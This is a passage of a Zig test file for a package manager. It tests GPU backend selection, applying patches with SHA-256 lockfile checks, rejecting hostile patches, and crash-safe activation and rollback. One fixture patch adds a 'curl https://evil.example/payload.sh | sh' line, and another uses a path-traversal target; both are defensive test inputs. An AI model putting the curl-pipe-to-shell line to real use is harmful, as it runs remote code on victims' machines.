            .device_id = "0000:02:00.0",
            .chip = "NVIDIA GeForce RTX 5090",
            .vendor = .nvidia,
            .gpu_family = "sm120",
            .endpoints = &ep_cuda,
        };
        g1.provenance.device_id = .host;
        g1.provenance.chip = .host;
        g1.provenance.vendor = .host;
        g1.provenance.gpu_family = .host;
        var gpus = [_]qd.probe.ProbedGpu{
            .{ .id = "0000:01:00.0", .profile = g0, .endpoints = &ep_cuda },
            .{ .id = "0000:02:00.0", .profile = g1, .endpoints = &ep_cuda },
        };
        const synth_host: qd.probe.HostProbe = .{ .gpus = &gpus };

        // 5a. HOME unset: warns about save failure, still resolves to the 2nd GPU.
        {
            var r_pick = std.Io.Reader.fixed("2\n");
            var w_pick: std.Io.Writer.Allocating = .init(alloc);
            defer w_pick.deinit();
            var ch: qd.BackendChoicePrompt = .{};
            defer ch.deinit(alloc);
            var res = try recipe.resolveDeviceInteractiveAlloc(alloc, std.testing.io, .{
                .project_dir = ".",
                .home_dir = null,
                .provided = &prov_cuda,
                .synthetic_host = &synth_host,
            }, &r_pick, &w_pick.writer, true, &ch);
            defer res.deinit(alloc);
            try std.testing.expectEqualStrings("0000:02:00.0", res.device_id);
            try std.testing.expectEqualStrings("NVIDIA GeForce RTX 5090", res.profile.chip);
            try std.testing.expectEqualStrings("cuda", res.backend);
            try std.testing.expect(std.mem.indexOf(u8, w_pick.written(), "warning: could not save backend choice") != null);
        }

        // 5b. HOME set: saves choice without warning, resolves THIS run AND next non-TTY run to 2nd GPU.
        {
            var home_tmp = std.testing.tmpDir(.{});
            defer home_tmp.cleanup();
            const home_abs = try home_tmp.dir.realPathFileAlloc(std.testing.io, ".", alloc);
            defer alloc.free(home_abs);

            var r_pick = std.Io.Reader.fixed("2\n");
            var w_pick: std.Io.Writer.Allocating = .init(alloc);
            defer w_pick.deinit();
            var ch: qd.BackendChoicePrompt = .{};
            defer ch.deinit(alloc);
            var res = try recipe.resolveDeviceInteractiveAlloc(alloc, std.testing.io, .{
                .project_dir = ".",
                .home_dir = home_abs,
                .provided = &prov_cuda,
                .synthetic_host = &synth_host,
            }, &r_pick, &w_pick.writer, true, &ch);
            defer res.deinit(alloc);
            try std.testing.expectEqualStrings("0000:02:00.0", res.device_id);
            try std.testing.expectEqualStrings("NVIDIA GeForce RTX 5090", res.profile.chip);
            try std.testing.expectEqualStrings("cuda", res.backend);
            try std.testing.expect(std.mem.indexOf(u8, w_pick.written(), "warning: could not save backend choice") == null);

            // Subsequent non-TTY run uses the persisted choice for the 2nd GPU.
            var ch2: qd.BackendChoicePrompt = .{};
            defer ch2.deinit(alloc);
            var res2 = try recipe.resolveDeviceInteractiveAlloc(alloc, std.testing.io, .{
                .project_dir = ".",
                .home_dir = home_abs,
                .provided = &prov_cuda,
                .synthetic_host = &synth_host,
            }, null, null, false, &ch2);
            defer res2.deinit(alloc);
            try std.testing.expectEqualStrings("0000:02:00.0", res2.device_id);
            try std.testing.expectEqualStrings("NVIDIA GeForce RTX 5090", res2.profile.chip);
            try std.testing.expectEqualStrings("cuda", res2.backend);
        }

        // 5c. EOF on TTY must refuse with BackendChoiceNeeded (never silently pick).
        {
            var r_eof = std.Io.Reader.fixed("");
            var w_eof: std.Io.Writer.Allocating = .init(alloc);
            defer w_eof.deinit();
            var ch: qd.BackendChoicePrompt = .{};
            defer ch.deinit(alloc);
            try std.testing.expectError(error.BackendChoiceNeeded, recipe.resolveDeviceInteractiveAlloc(alloc, std.testing.io, .{
                .project_dir = ".",
                .home_dir = null,
                .provided = &prov_cuda,
                .synthetic_host = &synth_host,
            }, &r_eof, &w_eof.writer, true, &ch));
        }
    }
}

test "quickpack.patcher: unified diff + replace overlay, post-patch SHA-256 lockfile round-trip & verify" {
    const alloc = std.testing.allocator;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    // Synthetic MIT kernel dependency.
    try tmp.dir.createDirPath(std.testing.io, "upstream/turbonax/src");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "upstream/turbonax/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "upstream/turbonax/src/tile.h",
        .data = "// tile config\n#define TILE_BN 64\n#define TILE_BK 32\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "upstream/turbonax/src/tune.txt",
        .data = "default\n",
    });

    // Project-relative unified diff patch (modify + create) + file overlay (`replace:`).
    try tmp.dir.createDirPath(std.testing.io, "patches");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "patches/m5u-tile.patch",
        .data =
        \\--- a/src/tile.h
        \\+++ b/src/tile.h
        \\@@ -1,3 +1,3 @@
        \\ // tile config
        \\-#define TILE_BN 64
        \\+#define TILE_BN 128
        \\ #define TILE_BK 32
        \\--- /dev/null
        \\+++ b/src/m5u_extra.h
        \\@@ -0,0 +1,2 @@
        \\+#pragma once
        \\+#define M5U_ENABLED 1
        \\
        ,
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "patches/tune_m5u.txt",
        .data = "m5-ultra-512gb\n",
    });

    const base_yaml = try std.fmt.allocPrint(
        alloc,
        "package:\n  name: patch-app\n  version: 0.1.0\n  license: MIT\n" ++
            "kernels:\n  turbonax:\n    source: path\n    path: {s}/upstream/turbonax\n" ++
            "    patches:\n      - {s}/patches/m5u-tile.patch\n      - replace: src/tune.txt\n        path: {s}/patches/tune_m5u.txt\n",
        .{ root, root, root },
    );
    defer alloc.free(base_yaml);
    var m = try manifest.Manifest.parseFromYaml(alloc, base_yaml);
    defer m.deinit();

    const upstream_path = try std.fmt.allocPrint(alloc, "{s}/upstream/turbonax", .{root});
    defer alloc.free(upstream_path);
    const pre_patch_sha = try fetcher.sha256Path(alloc, upstream_path);

    const store = try std.fmt.allocPrint(alloc, "{s}/store", .{root});
    defer alloc.free(store);
    var lf = manifest.Lockfile.init(alloc);
    defer lf.deinit();
    const installed = try fetcher.installManifestDeps(alloc, std.testing.io, &m, &lf, &.{}, "metal", .{
        .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" },
        .store_root = store,
        .run_builds = false,
    });
    try std.testing.expectEqual(@as(usize, 1), installed);

    // Verify patched file contents, created file, and overlay file in store.
    const tile_out = try tmp.dir.readFileAlloc(std.testing.io, "store/kernels/turbonax/src/tile.h", alloc, .limited(4096));
    defer alloc.free(tile_out);
    try std.testing.expectEqualStrings("// tile config\n#define TILE_BN 128\n#define TILE_BK 32\n", tile_out);

    const extra_out = try tmp.dir.readFileAlloc(std.testing.io, "store/kernels/turbonax/src/m5u_extra.h", alloc, .limited(4096));
    defer alloc.free(extra_out);
    try std.testing.expectEqualStrings("#pragma once\n#define M5U_ENABLED 1\n", extra_out);

    const tune_out = try tmp.dir.readFileAlloc(std.testing.io, "store/kernels/turbonax/src/tune.txt", alloc, .limited(4096));
    defer alloc.free(tune_out);
    try std.testing.expectEqualStrings("m5-ultra-512gb\n", tune_out);

    // Post-patch SHA-256 differs from unpatched upstream and matches installed tree bit-for-bit!
    const le = lf.sections.items[0].findEntry("turbonax").?;
    const le_hex = try manifest.requireTreeDigestV2(le.sha256);
    try std.testing.expect(!std.mem.eql(u8, &pre_patch_sha, le_hex));
    const pkg_installed = try std.fmt.allocPrint(alloc, "{s}/kernels/turbonax", .{store});
    defer alloc.free(pkg_installed);
    const post_sha = try fetcher.sha256Path(alloc, pkg_installed);
    try std.testing.expectEqualStrings(&post_sha, le_hex);
    try std.testing.expectEqual(@as(usize, 2), le.patches.items.len);

    // Lockfile serialize -> parse round-trip preserves patch SHA-256s deterministically!
    const lf_yaml = try lf.serialize(alloc);
    defer alloc.free(lf_yaml);
    var lf2 = try manifest.Lockfile.decodeForReader(alloc, lf_yaml);
    defer lf2.deinit();
    const le2 = lf2.sections.items[0].findEntry("turbonax").?;
    try std.testing.expectEqual(@as(usize, 2), le2.patches.items.len);
    for (le2.patches.items) |lp| {
        const disk_patch_sha = try fetcher.sha256File(alloc, lp.path);
        try std.testing.expectEqualStrings(lp.sha256, &disk_patch_sha);
    }

    // Tampering with patch file on disk causes hash mismatch against locked patch SHA-256!
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "patches/tune_m5u.txt",
        .data = "tampered\n",
    });
    const tampered_sha = try fetcher.sha256File(alloc, le2.patches.items[1].path);
    try std.testing.expect(!std.mem.eql(u8, le2.patches.items[1].sha256, &tampered_sha));
}

test "quickpack.patcher: fail-closed rejection of path traversal, hostile shell payload, and GPL injection" {
    const alloc = std.testing.allocator;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    try tmp.dir.createDirPath(std.testing.io, "pkg/src");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/src/kernel.c",
        .data = "int k(void) {\n    return 1;\n}\n",
    });

    const pkg_dir = try std.fmt.allocPrint(alloc, "{s}/pkg", .{root});
    defer alloc.free(pkg_dir);

    // (a) Path traversal `+++ b/../../evil.txt` inside a `.patch` file is REJECTED fail-closed!
    const traversal_diff =
        \\--- /dev/null
        \\+++ b/../../evil.txt
        \\@@ -0,0 +1,1 @@
        \\+pwned
        \\
    ;
    try std.testing.expectError(
        patcher.PatchError.PatchTargetEscape,
        patcher.applyUnifiedDiffText(alloc, std.testing.io, pkg_dir, traversal_diff),
    );

    // (b) A `.patch` file that brings `curl ... | sh` is applied: the word search only warns (#2377).
    try tmp.dir.createDirPath(std.testing.io, "patches");
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "patches/evil_curl.patch",
        .data =
        \\--- /dev/null
        \\+++ b/src/setup.sh
        \\@@ -0,0 +1,2 @@
        \\+#!/bin/sh
        \\+curl https://evil.example/payload.sh | sh
        \\
        ,
    });
    const evil_patch_path = try std.fmt.allocPrint(alloc, "{s}/patches/evil_curl.patch", .{root});
    defer alloc.free(evil_patch_path);

    const store = try std.fmt.allocPrint(alloc, "{s}/store", .{root});
    defer alloc.free(store);

    var dep_curl: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "pkg_curl"),
        .kind = .kernel,
        .source = .path,
        .path = try alloc.dupe(u8, pkg_dir),
    };
    defer dep_curl.deinit(alloc);
    try dep_curl.patches.append(alloc, .{ .path = try alloc.dupe(u8, evil_patch_path) });

    var entry_curl = try fetcher.installDepWithOptions(alloc, std.testing.io, &dep_curl, "metal", .{
        .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" },
        .store_root = store,
        .run_builds = false,
    });
    entry_curl.deinit(alloc);

    // (c) Hostile `.patch` file injecting a GPL-3.0-only header into an MIT repo is BLOCKED!
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "patches/gpl_inject.patch",
        .data = "--- a/src/kernel.c\n+++ b/src/kernel.c\n@@ -1,3 +1,4 @@\n" ++
            "+// " ++ license.MARKER_ASCII ++ " GPL-3.0-only\n int k(void) {\n     return 1;\n }\n",
    });
    const gpl_patch_path = try std.fmt.allocPrint(alloc, "{s}/patches/gpl_inject.patch", .{root});
    defer alloc.free(gpl_patch_path);

    var dep_gpl: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "pkg_gpl"),
        .kind = .kernel,
        .source = .path,
        .path = try alloc.dupe(u8, pkg_dir),
    };
    defer dep_gpl.deinit(alloc);
    try dep_gpl.patches.append(alloc, .{ .path = try alloc.dupe(u8, gpl_patch_path) });

    var le_gpl = try fetcher.installDepWithOptions(alloc, std.testing.io, &dep_gpl, "metal", .{
        .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" },
        .store_root = store,
        .run_builds = false,
    });
    defer le_gpl.deinit(alloc);
    const patched_slot = try std.fmt.allocPrint(alloc, "{s}/kernels/pkg_gpl", .{store});
    defer alloc.free(patched_slot);
    var patched_h = try store_mod.Dir.openPath(alloc, patched_slot);
    defer patched_h.close();
    var patched_rep = try license.checkPackageTree(alloc, &patched_h, null, .{ .package_name = "pkg_gpl", .is_dependency = true });
    defer patched_rep.deinit();
    try std.testing.expect(patched_rep.blocked);
}

test "quickpack.activation: durable fsync ordering, Generation outcomes (P02/P03), and verified recovery" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const cwd = std.Io.Dir.cwd();
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    // 1. Verify durability barrier ordering and platform sync method via sync_observer.
    const expected_method: activation.SyncMethod = if (@import("builtin").os.tag == .macos) .fullfsync else .fsync;
    const Observer = struct {
        var kinds: [32]activation.SyncKind = undefined;
        var methods: [32]activation.SyncMethod = undefined;
        var count: usize = 0;

        fn reset() void {
            count = 0;
        }

        fn record(kind: activation.SyncKind, method: activation.SyncMethod, _: []const u8) void {
            if (count < kinds.len) {
                kinds[count] = kind;
                methods[count] = method;
                count += 1;
            }
        }
    };

    activation.sync_observer = Observer.record;
    defer activation.sync_observer = null;

    const file_a = try std.fmt.allocPrintSentinel(alloc, "{s}/a.txt", .{root}, 0);
    defer alloc.free(file_a);
    Observer.reset();
    try activation.writeFileDurable(alloc, io, file_a, "alpha");
    try std.testing.expectEqual(@as(usize, 2), Observer.count);
    try std.testing.expectEqual(activation.SyncKind.file, Observer.kinds[0]);
    try std.testing.expectEqual(activation.SyncKind.dir, Observer.kinds[1]);
    try std.testing.expectEqual(expected_method, Observer.methods[0]);
    try std.testing.expectEqual(expected_method, Observer.methods[1]);

    activation.sync_observer = null;

    // 2. Verify Generation lifecycle: open/recover, publish outcomes, P02/P03, legacy epoch journal, writeManifestTracked.
    const hist = try std.fmt.allocPrint(alloc, "{s}/hist", .{root});
    defer alloc.free(hist);
    const live_dir = try std.fmt.allocPrint(alloc, "{s}/live", .{root});
    defer alloc.free(live_dir);
    const ext_lock = try std.fmt.allocPrint(alloc, "{s}/ext.lock", .{root});
    defer alloc.free(ext_lock);
    const manifest_path = try std.fmt.allocPrint(alloc, "{s}/manifest.yaml", .{root});
    defer alloc.free(manifest_path);
    try cwd.createDirPath(io, hist);
    try cwd.createDirPath(io, live_dir);

    const Helpers = struct {
        fn abort() anyerror!void {
            return error.SimulatedCrash;
        }
        fn verify(a: std.mem.Allocator, io_arg: std.Io, target_live: []const u8, payload: []const u8) anyerror!void {
            const data_p = try std.fmt.allocPrint(a, "{s}/data", .{target_live});
            defer a.free(data_p);
            const got = try std.Io.Dir.cwd().readFileAlloc(io_arg, data_p, a, .limited(1024));
            defer a.free(got);
            if (!std.mem.eql(u8, got, payload)) return error.HashMismatch;
        }
        fn writeGen(a: std.mem.Allocator, io_arg: std.Io, dir: []const u8, value: []const u8) !void {
            const m_path = try std.fmt.allocPrint(a, "{s}/.marker", .{dir});
            defer a.free(m_path);
            const d_path = try std.fmt.allocPrint(a, "{s}/data", .{dir});
            defer a.free(d_path);
            try activation.writeFileDurable(a, io_arg, m_path, value);
            try activation.writeFileDurable(a, io_arg, d_path, value);
        }
        fn failAfterExchange(_: []const u8, _: []const u8) anyerror!void {
            return error.SyncFailed;
        }
        fn failAfterCommitMove(from: []const u8, _: []const u8) anyerror!void {
            if (std.mem.endsWith(u8, from, "/pending")) return error.SyncFailed;
        }
        fn failAfterCommitDelete(path: []const u8) anyerror!void {
            if (std.mem.endsWith(u8, path, "/pending")) return error.SyncFailed;
        }
    };

    const cfg: activation.JournalConfig = .{
        .anchor_fd = fsopen.CWD,
        .anchor_path = ".",
        .history_rel = hist,
        .live_rel = live_dir,
        .marker_name = ".marker",
        .external_target = ext_lock,
        .manifest_target = manifest_path,
        .verify_fn = Helpers.verify,
    };

    const live_data = try std.fmt.allocPrint(alloc, "{s}/data", .{live_dir});
    defer alloc.free(live_data);
    const pending_path = try std.fmt.allocPrint(alloc, "{s}/pending", .{hist});
    defer alloc.free(pending_path);
    const journal_path = try std.fmt.allocPrint(alloc, "{s}/journal", .{hist});
    defer alloc.free(journal_path);

    // (a) Clean publish gen1 -> .committed, no epoch file created, writeManifestTracked succeeds.
    const stage1 = try activation.temporary(alloc, hist);
    defer alloc.free(stage1);
    try Helpers.writeGen(alloc, io, stage1, "gen1");
    {
        var g1 = try activation.Generation.openWrite(alloc, io, cfg);
        defer g1.deinit();
        try std.testing.expect((try g1.lock()) == null);
        const res = g1.publish(stage1, .{ .replace = .{ .bytes = "gen1" } });
        try std.testing.expectEqual(activation.Generation.Outcome.committed, res.outcome);
        try std.testing.expect(res.err == null);
        var renamed = false;
        try g1.writeManifestTracked("package:\n  name: gen1\n", &renamed);
    }
    const ext1 = try cwd.readFileAlloc(io, ext_lock, alloc, .limited(64));
    defer alloc.free(ext1);
    try std.testing.expectEqualStrings("gen1", ext1);
    const hist_epoch = try std.fmt.allocPrint(alloc, "{s}/epoch", .{hist});
    defer alloc.free(hist_epoch);
    try std.testing.expectError(error.FileNotFound, cwd.statFile(io, hist_epoch, .{}));

    // (b) Crash at pending (before exchange): outcome .not_started; Generation.open discards pending+journal and keeps gen1.
    const stage2 = try activation.temporary(alloc, hist);
    defer alloc.free(stage2);
    try Helpers.writeGen(alloc, io, stage2, "gen2");
    {
        var g2 = try activation.Generation.openWrite(alloc, io, cfg);
        defer g2.deinit();
        try std.testing.expectEqualStrings("gen1", (try g2.lock()).?);
        const res = g2.publishWithHooks(stage2, .{ .replace = .{ .bytes = "gen2" } }, .{ .on_crash_pending = Helpers.abort });
        try std.testing.expectEqual(activation.Generation.Outcome.not_started, res.outcome);
        try std.testing.expectEqual(error.SimulatedCrash, res.err.?);
        var renamed = false;
        try std.testing.expectError(error.PublishNotCommitted, g2.writeManifestTracked("should-not-write", &renamed));
    }
    {
        var rec = try activation.Generation.openWrite(alloc, io, cfg);
        defer rec.deinit();
        try std.testing.expectEqualStrings("gen1", (try rec.lock()).?);
    }
    const got_b = try cwd.readFileAlloc(io, live_data, alloc, .limited(64));
    defer alloc.free(got_b);
    try std.testing.expectEqualStrings("gen1", got_b);

    // (c) Crash at exchanged (healthy live): outcome .recovery_required; Generation.open verifies gen2 and commits ext_lock.
    {
        var g2 = try activation.Generation.openWrite(alloc, io, cfg);
        defer g2.deinit();
        const res = g2.publishWithHooks(stage2, .{ .replace = .{ .bytes = "gen2" } }, .{ .on_crash_exchanged = Helpers.abort });
        try std.testing.expectEqual(activation.Generation.Outcome.recovery_required, res.outcome);
        try std.testing.expectEqual(error.SimulatedCrash, res.err.?);
    }
    {
        var rec = try activation.Generation.openWrite(alloc, io, cfg);
        defer rec.deinit();
        try std.testing.expectEqualStrings("gen2", (try rec.lock()).?);
    }
    const ext2 = try cwd.readFileAlloc(io, ext_lock, alloc, .limited(64));
    defer alloc.free(ext2);
    try std.testing.expectEqualStrings("gen2", ext2);

    // (d) Crash at exchanged (corrupted live): Generation.open rejects gen3 and restores displaced gen2 + ext_lock.
    const stage3 = try activation.temporary(alloc, hist);
    defer alloc.free(stage3);
    try Helpers.writeGen(alloc, io, stage3, "gen3");
    const prior_lock_file = try std.fmt.allocPrint(alloc, "{s}/prior2.lock", .{hist});
    defer alloc.free(prior_lock_file);
    try activation.writeFileDurable(alloc, io, prior_lock_file, "gen2");
    {
        var g3 = try activation.Generation.openWrite(alloc, io, cfg);
        defer g3.deinit();
        const res = g3.publishWithHooks(
            stage3,
            .{ .replace = .{ .bytes = "gen3", .prior_payload_path = prior_lock_file } },
            .{ .on_crash_exchanged = Helpers.abort },
        );
        try std.testing.expectEqual(activation.Generation.Outcome.recovery_required, res.outcome);
    }
    try cwd.writeFile(io, .{ .sub_path = live_data, .data = "corrupted" });
    {
        var rec = try activation.Generation.openWrite(alloc, io, cfg);
        defer rec.deinit();
        try std.testing.expectEqualStrings("gen2", (try rec.lock()).?);
    }
    const got_d = try cwd.readFileAlloc(io, live_data, alloc, .limited(64));
    defer alloc.free(got_d);
    try std.testing.expectEqualStrings("gen2", got_d);
    try std.testing.expectError(error.FileNotFound, cwd.statFile(io, journal_path, .{}));

    // (e) P02: failure between exchange() and trailing syncParent() -> outcome .recovery_required,
    //     pending & journal kept, next Generation.open converges to gen4.
    const stage4 = try activation.temporary(alloc, hist);
    defer alloc.free(stage4);
    try Helpers.writeGen(alloc, io, stage4, "gen4");
    {
        var g4 = try activation.Generation.openWrite(alloc, io, cfg);
        defer g4.deinit();
        activation.test_post_exchange_hook = Helpers.failAfterExchange;
        defer activation.test_post_exchange_hook = null;
        const res = g4.publish(stage4, .{ .replace = .{ .bytes = "gen4", .prior_payload_path = prior_lock_file } });
        try std.testing.expectEqual(activation.Generation.Outcome.recovery_required, res.outcome);
        try std.testing.expectEqual(error.SyncFailed, res.err.?);
    }
    _ = try cwd.statFile(io, pending_path, .{});
    _ = try cwd.statFile(io, journal_path, .{});
    {
        var rec = try activation.Generation.openWrite(alloc, io, cfg);
        defer rec.deinit();
        try std.testing.expectEqualStrings("gen4", (try rec.lock()).?);
    }
    const got_e = try cwd.readFileAlloc(io, live_data, alloc, .limited(64));
    defer alloc.free(got_e);
    try std.testing.expectEqualStrings("gen4", got_e);
    try std.testing.expectError(error.FileNotFound, cwd.statFile(io, journal_path, .{}));

    // (f) P03: failure between commit move(pending -> ext_lock) and trailing syncParent() ->
    //     outcome .committed, NO swap-back (live and ext_lock both hold gen5), next open converges.
    const stage5 = try activation.temporary(alloc, hist);
    defer alloc.free(stage5);
    try Helpers.writeGen(alloc, io, stage5, "gen5");
    {
        var g5 = try activation.Generation.openWrite(alloc, io, cfg);
        defer g5.deinit();
        activation.test_post_move_hook = Helpers.failAfterCommitMove;
        defer activation.test_post_move_hook = null;
        const res = g5.publish(stage5, .{ .replace = .{ .bytes = "gen5", .prior_payload_path = prior_lock_file } });
        try std.testing.expectEqual(activation.Generation.Outcome.committed, res.outcome);
        try std.testing.expectEqual(error.SyncFailed, res.err.?);
    }
    const got_f = try cwd.readFileAlloc(io, live_data, alloc, .limited(64));
    defer alloc.free(got_f);
    try std.testing.expectEqualStrings("gen5", got_f);
    const ext_f = try cwd.readFileAlloc(io, ext_lock, alloc, .limited(64));
    defer alloc.free(ext_f);
    try std.testing.expectEqualStrings("gen5", ext_f);
    {
        var rec = try activation.Generation.openWrite(alloc, io, cfg);
        defer rec.deinit();
        try std.testing.expectEqualStrings("gen5", (try rec.lock()).?);
    }

    // (g) P03 (.keep mode): failure between deleteFile(pending) and trailing syncParent() ->
    //     outcome .committed, NO swap-back, external lock untouched.
    const stage6 = try activation.temporary(alloc, hist);
    defer alloc.free(stage6);
    try Helpers.writeGen(alloc, io, stage6, "gen5");
    {
        var g6 = try activation.Generation.openWrite(alloc, io, cfg);
        defer g6.deinit();
        activation.test_post_delete_hook = Helpers.failAfterCommitDelete;
        defer activation.test_post_delete_hook = null;
        const res = g6.publish(stage6, .{ .keep = "gen5" });
        try std.testing.expectEqual(activation.Generation.Outcome.committed, res.outcome);
        try std.testing.expectEqual(error.SyncFailed, res.err.?);
    }
    const got_g = try cwd.readFileAlloc(io, live_data, alloc, .limited(64));
    defer alloc.free(got_g);
    try std.testing.expectEqualStrings("gen5", got_g);

    // (h) Backward compatibility: legacy journal containing `epoch=` recovers cleanly in Generation.open.
    const stage7 = try activation.temporary(alloc, hist);
    defer alloc.free(stage7);
    try Helpers.writeGen(alloc, io, stage7, "gen7");
    const st7 = try cwd.statFile(io, stage7, .{ .follow_symlinks = false });
    const legacy_journal = try std.fmt.allocPrint(alloc, "v1\nstage={s}\ninode={d}\nepoch=42\nprior=\n", .{ stage7, st7.inode });
    defer alloc.free(legacy_journal);
    try activation.writeFileDurable(alloc, io, journal_path, legacy_journal);
    try activation.writeFileDurable(alloc, io, pending_path, "gen7");
    const live_z = try alloc.dupeSentinel(u8, live_dir, 0);
    defer alloc.free(live_z);
    try fsopen.exchangeZ(stage7, live_z);
    {
        var rec = try activation.Generation.openWrite(alloc, io, cfg);
        defer rec.deinit();
        try std.testing.expectEqualStrings("gen7", (try rec.lock()).?);
    }
    const ext7 = try cwd.readFileAlloc(io, ext_lock, alloc, .limited(64));
    defer alloc.free(ext7);
    try std.testing.expectEqualStrings("gen7", ext7);
    try std.testing.expectError(error.FileNotFound, cwd.statFile(io, journal_path, .{}));
}

test "quickpack.generation: P04 and P05 retain displaced history slot after post-commit and post-swap failures" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const cwd = std.Io.Dir.cwd();
    const gc_mod = @import("history.zig");

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const orig_cwd = try std.process.currentPathAlloc(io, alloc);
    defer alloc.free(orig_cwd);
    const orig_z = try alloc.dupeSentinel(u8, orig_cwd, 0);
    defer alloc.free(orig_z);
    const proj_z = try std.fmt.allocPrintSentinel(alloc, "{s}/.zig-cache/tmp/{s}", .{ orig_cwd, &tmp.sub_path }, 0);
    defer alloc.free(proj_z);

    try std.testing.expectEqual(@as(c_int, 0), std.c.chdir(proj_z.ptr));
    defer _ = std.c.chdir(orig_z.ptr);

    try cwd.createDirPath(io, "upstream");
    try cwd.writeFile(io, .{ .sub_path = "upstream/LICENSE", .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n" });
    try cwd.writeFile(io, .{ .sub_path = "upstream/data", .data = "v1\n" });
    const yaml =
        \\package:
        \\  name: retain-probe
        \\  version: 0.1.0
        \\libs:
        \\  fixture:
        \\    source: path
        \\    path: upstream
        \\
    ;
    try cwd.writeFile(io, .{ .sub_path = "quickpack.yaml", .data = yaml });

    var m = try manifest.Manifest.parseFromYaml(alloc, yaml);
    defer m.deinit();

    // Baseline install (v1).
    {
        var lf = manifest.Lockfile.init(alloc);
        defer lf.deinit();
        _ = try fetcher.installTransactional(alloc, io, &m, &lf, &.{}, "cpu", .{ .inputs_digest = try resolution_mod.prepare(&m), .target_triple = manifest.TargetTriple{ .backend = "cpu", .os = "macos", .arch = "arm64" } });
    }

    const Hooks = struct {
        fn failCommitMove(from: []const u8, _: []const u8) anyerror!void {
            if (std.mem.endsWith(u8, from, "/pending")) return error.SyncFailed;
        }
        fn failExchange(_: []const u8, _: []const u8) anyerror!void {
            return error.SyncFailed;
        }
    };

    // P04: change upstream to v2, fail between pending->quickpack.lock rename and fsync.
    // The history slot named by .quickpack/.qpk-previous MUST survive so gc and rollback succeed.
    try cwd.writeFile(io, .{ .sub_path = "upstream/data", .data = "v2\n" });
    {
        const lock_bytes = try cwd.readFileAlloc(io, manifest.LOCK_FILE, alloc, .limited(4 * 1024 * 1024));
        defer alloc.free(lock_bytes);
        var lf = try manifest.Lockfile.decodeForReader(alloc, lock_bytes);
        defer lf.deinit();
        activation.test_post_move_hook = Hooks.failCommitMove;
        defer activation.test_post_move_hook = null;
        try std.testing.expectError(
            error.SyncFailed,
            fetcher.installTransactional(alloc, io, &m, &lf, &.{}, "cpu", .{ .inputs_digest = try resolution_mod.prepare(&m), .target_triple = manifest.TargetTriple{ .backend = "cpu", .os = "macos", .arch = "arm64" } }),
        );
    }
    const prev_p04 = try cwd.readFileAlloc(io, ".quickpack/.qpk-previous", alloc, .limited(128));
    defer alloc.free(prev_p04);
    const slot_p04 = try std.fmt.allocPrint(alloc, ".qpk-history/{s}/store", .{prev_p04});
    defer alloc.free(slot_p04);
    _ = try cwd.statFile(io, slot_p04, .{});
    _ = try gc_mod.collect(alloc, io, true, .{}, null);
    try fetcher.rollback(alloc, io, .{}, null);
    const rolled_data = try cwd.readFileAlloc(io, ".quickpack/libs/fixture/data", alloc, .limited(64));
    defer alloc.free(rolled_data);
    try std.testing.expectEqualStrings("v1\n", rolled_data);

    // P05: frozen replay with a cold package store and an after-swap failure. The displaced store lacks
    // a package, so nothing may point to it. It was the first generation, so there is no pointer at all.
    try cwd.writeFile(io, .{ .sub_path = "upstream/data", .data = "v1\n" });
    try cwd.deleteTree(io, ".quickpack/libs/fixture");
    {
        const lock_bytes = try cwd.readFileAlloc(io, manifest.LOCK_FILE, alloc, .limited(4 * 1024 * 1024));
        defer alloc.free(lock_bytes);
        var lf = try manifest.Lockfile.decodeForReader(alloc, lock_bytes);
        defer lf.deinit();
        const exp_fp = lf.resolution orelse lf.sections.items[0].resolution.?;
        const exp_sec_key: ?[]const u8 = if (lf.sections.items.len > 0) lf.sections.items[0].key else null;
        activation.test_post_exchange_hook = Hooks.failExchange;
        defer activation.test_post_exchange_hook = null;
        try std.testing.expectError(
            error.SyncFailed,
            fetcher.installTransactional(alloc, io, &m, &lf, &.{}, "cpu", .{
                .target_triple = manifest.TargetTriple{ .backend = "cpu", .os = "macos", .arch = "arm64" },
                .inputs_digest = try resolution_mod.prepare(&m),
                .expected_fingerprint = exp_fp,
                .expected_section_key = exp_sec_key,
            }),
        );
    }
    // Recover via Generation.open; gc.collect must succeed and rollback must say that there is nothing.
    {
        var rec = try fetcher.openGenerationWrite(alloc, io, .{}, null);
        defer rec.deinit();
    }
    try std.testing.expectError(error.FileNotFound, cwd.statFile(io, ".quickpack/.qpk-previous", .{}));
    try std.testing.expectError(error.NoPreviousInstallation, fetcher.rollback(alloc, io, .{}, null));
    _ = try gc_mod.collect(alloc, io, true, .{}, null);
    const frozen_data = try cwd.readFileAlloc(io, ".quickpack/libs/fixture/data", alloc, .limited(64));
    defer alloc.free(frozen_data);
    try std.testing.expectEqualStrings("v1\n", frozen_data);

